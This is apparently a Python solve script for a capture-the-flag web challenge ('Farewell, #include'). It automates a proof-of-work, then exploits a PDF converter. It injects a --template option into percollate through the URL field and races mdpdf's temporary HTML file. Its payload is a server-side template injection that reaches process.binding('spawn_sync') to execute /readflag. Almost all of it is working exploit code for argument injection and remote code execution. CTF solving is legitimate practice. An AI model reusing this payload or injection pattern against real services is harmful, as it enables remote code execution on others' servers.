#!/usr/bin/env python3
"""Fresh reproducible solve for Farewell, #include.

Creates a fresh challenge instance, races mdpdf's known temporary HTML path into
percollate's injected --template option, and prints the flag returned by:

  /readflag give me the flag

No external PDF tools are required; the tiny extractor handles Chrome's
FlateDecode streams and ToUnicode maps well enough for this challenge output.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import queue
import re
import threading
import time
import zlib
from pathlib import Path
from urllib.parse import quote, urljoin

import requests


BASE = os.environ.get("TARGET_BASE", "http://txg.chal2.teagod.tech:8988/").rstrip("/") + "/"
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "verify_race_solve"
OUT.mkdir(exist_ok=True)


def save(label: str, resp: requests.Response) -> Path:
    prefix = OUT / re.sub(r"[^A-Za-z0-9_.-]+", "_", label).strip("_")
    prefix.with_suffix(".headers").write_text(
        f"URL: {resp.url}\nSTATUS: {resp.status_code}\n"
        + "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
        + "\n",
        errors="replace",
    )
    body = prefix.with_suffix(".body")
    body.write_bytes(resp.content)
    return body


def has_leading_zero_bits(digest: bytes, bits: int) -> bool:
    full = bits // 8
    if any(digest[i] for i in range(full)):
        return False
    rest = bits % 8
    return rest == 0 or (digest[full] >> (8 - rest)) == 0


def solve_pow(challenge: str, difficulty: int) -> int:
    nonce = 0
    while True:
        if has_leading_zero_bits(hashlib.sha256(f"{challenge}:{nonce}".encode()).digest(), difficulty):
            return nonce
        nonce += 1


def extract_urls(text: str) -> list[str]:
    urls = set(re.findall(r"https?://[^\s\"'<>]+", text))
    for attr in ("href", "action", "src"):
        for match in re.finditer(attr + r"\s*=\s*[\"']([^\"']+)[\"']", text, re.I):
            urls.add(urljoin(BASE, match.group(1)))
    return sorted(u.rstrip(".,)];") for u in urls)


def create_instance() -> str:
    session = requests.Session()
    session.headers.update({"User-Agent": "ctf-verify-race/1.0"})
    root = session.get(BASE, timeout=15)
    save("root", root)
    existing = [u for u in extract_urls(root.text) if "google.com/recaptcha" not in u and ":8988" not in u]
    if existing:
        app = existing[0].rstrip("/") + "/"
        (OUT / "instance.json").write_text(json.dumps({"app": app, "reused": True}, indent=2) + "\n")
        return app
    chal_m = re.search(r"powChallenge\s*=\s*'([^']+)'", root.text)
    diff_m = re.search(r"powDifficultyBits\s*=\s*(\d+)", root.text)
    if not chal_m or not diff_m:
        raise RuntimeError("could not parse PoW")
    nonce = solve_pow(chal_m.group(1), int(diff_m.group(1)))
    created = session.post(urljoin(BASE, "/create"), data={"pow_nonce": str(nonce), "captcha": ""}, timeout=30)
    save("create", created)
    urls = [u for u in extract_urls(created.text) if "google.com/recaptcha" not in u and ":8988" not in u]
    if not urls:
        raise RuntimeError("no app URL from create")
    app = urls[0].rstrip("/") + "/"
    for i in range(25):
        try:
            r = requests.get(app, timeout=5)
            save(f"ready_{i:02d}", r)
            if r.status_code == 200 and "PDF Converter" in r.text:
                (OUT / "instance.json").write_text(json.dumps({"app": app}, indent=2) + "\n")
                return app
        except Exception as exc:
            (OUT / f"ready_{i:02d}.error").write_text(repr(exc) + "\n")
        time.sleep(2)
    raise RuntimeError(f"app not ready: {app}")


def controlled_url(markdown: str) -> str:
    return "https://httpbun.com/base64/" + quote(base64.b64encode(markdown.encode()).decode(), safe="")


def extract_pdf_textish(pdf: bytes) -> str:
    chunks = [pdf.decode("latin-1", "ignore")]
    streams: list[bytes] = []
    pos = 0
    while True:
        stream = pdf.find(b"stream", pos)
        if stream < 0:
            break
        start = stream + len(b"stream")
        if pdf[start:start + 2] == b"\r\n":
            start += 2
        elif pdf[start:start + 1] in (b"\r", b"\n"):
            start += 1
        end = pdf.find(b"endstream", start)
        if end < 0:
            break
        raw = pdf[start:end].strip(b"\r\n")
        header = pdf[max(0, stream - 300):stream]
        if b"FlateDecode" in header:
            try:
                raw = zlib.decompress(raw)
            except Exception:
                pass
        streams.append(raw)
        chunks.append(raw.decode("latin-1", "ignore"))
        pos = end + len(b"endstream")

    cmap: dict[int, str] = {}
    for raw in streams:
        text = raw.decode("latin-1", "ignore")
        for block in re.findall(r"beginbfchar(.*?)endbfchar", text, flags=re.S):
            for src, dst in re.findall(r"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>", block):
                cmap[int(src, 16)] = chr(int(dst, 16))
        for block in re.findall(r"beginbfrange(.*?)endbfrange", text, flags=re.S):
            for start, end, dst in re.findall(r"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>", block):
                start_i = int(start, 16)
                end_i = int(end, 16)
                dst_i = int(dst, 16)
                for code in range(start_i, end_i + 1):
                    cmap[code] = chr(dst_i + code - start_i)
    if cmap:
        decoded = []
        for raw in streams:
            text = raw.decode("latin-1", "ignore")
            for hexstr in re.findall(r"<([0-9A-Fa-f]{4,})>\s*Tj", text):
                chars = []
                for i in range(0, len(hexstr) - 3, 4):
                    chars.append(cmap.get(int(hexstr[i:i + 4], 16), ""))
                if chars:
                    decoded.append("".join(chars))
        chunks.append("\n".join(decoded))
    return "\n".join(chunks)


def start_mdpdf(app: str, round_no: int, payload: str, q: queue.Queue) -> threading.Thread:
    # The busy-loop runs in Chromium after _temp.html has been written. It widens
    # the template race without needing a flaky external slow resource.
    markdown = f"""# verify race {round_no}

<div>{payload}</div>
<script>
const end = Date.now() + 4500;
while (Date.now() < end) {{}}
</script>
"""
    url = controlled_url(markdown)

    def worker() -> None:
        try:
            r = requests.post(app + "convert", data={"converter": "markdown-pdf", "url": url}, timeout=70)
            save(f"round_{round_no:02d}_mdpdf", r)
            q.put({"status": r.status_code, "bytes": len(r.content)})
        except Exception as exc:
            q.put({"error": repr(exc)})

    thread = threading.Thread(target=worker, daemon=True)
    thread.start()
    return thread


def try_render(app: str, round_no: int) -> str | None:
    arg = "--template=/tmp/output/_temp.html http://127.0.0.1:3001/"
    r = requests.post(app + "convert", data={"converter": "lite-pdf", "url": arg}, timeout=50)
    body_path = save(f"round_{round_no:02d}_percollate", r)
    if r.status_code != 200 or not r.content.startswith(b"%PDF"):
        return None
    text = extract_pdf_textish(r.content)
    (OUT / f"round_{round_no:02d}_percollate.txt").write_text(text, errors="replace")
    match = re.search(r"NHNC\{[^}\r\n]+\}", text)
    if match:
        return match.group(0)
    return None


def main() -> int:
    app = create_instance()
    payload = (
        "RCE_PROBE_{{ items.constructor.constructor("
        "\"return process.binding('spawn_sync').spawn({file:'/readflag',args:['/readflag','give','me','the','flag'],"
        "stdio:[{type:'pipe',readable:true,writable:false},{type:'pipe',readable:false,writable:true},{type:'pipe',readable:false,writable:true}]}).output[1].toString()\""
        ")() }}"
    )
    attempts = []
    for round_no in range(1, 9):
        q: queue.Queue = queue.Queue()
        thread = start_mdpdf(app, round_no, payload, q)
        time.sleep(0.03)
        flag = try_render(app, round_no)
        thread.join(timeout=5)
        holder = None
        try:
            holder = q.get_nowait()
        except queue.Empty:
            holder = {"pending": True}
        attempts.append({"round": round_no, "holder": holder, "flag": flag})
        (OUT / "attempts.json").write_text(json.dumps(attempts, indent=2, sort_keys=True) + "\n")
        if flag:
            print(flag, flush=True)
            return 0
        time.sleep(0.2)
    print("no flag reproduced", flush=True)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
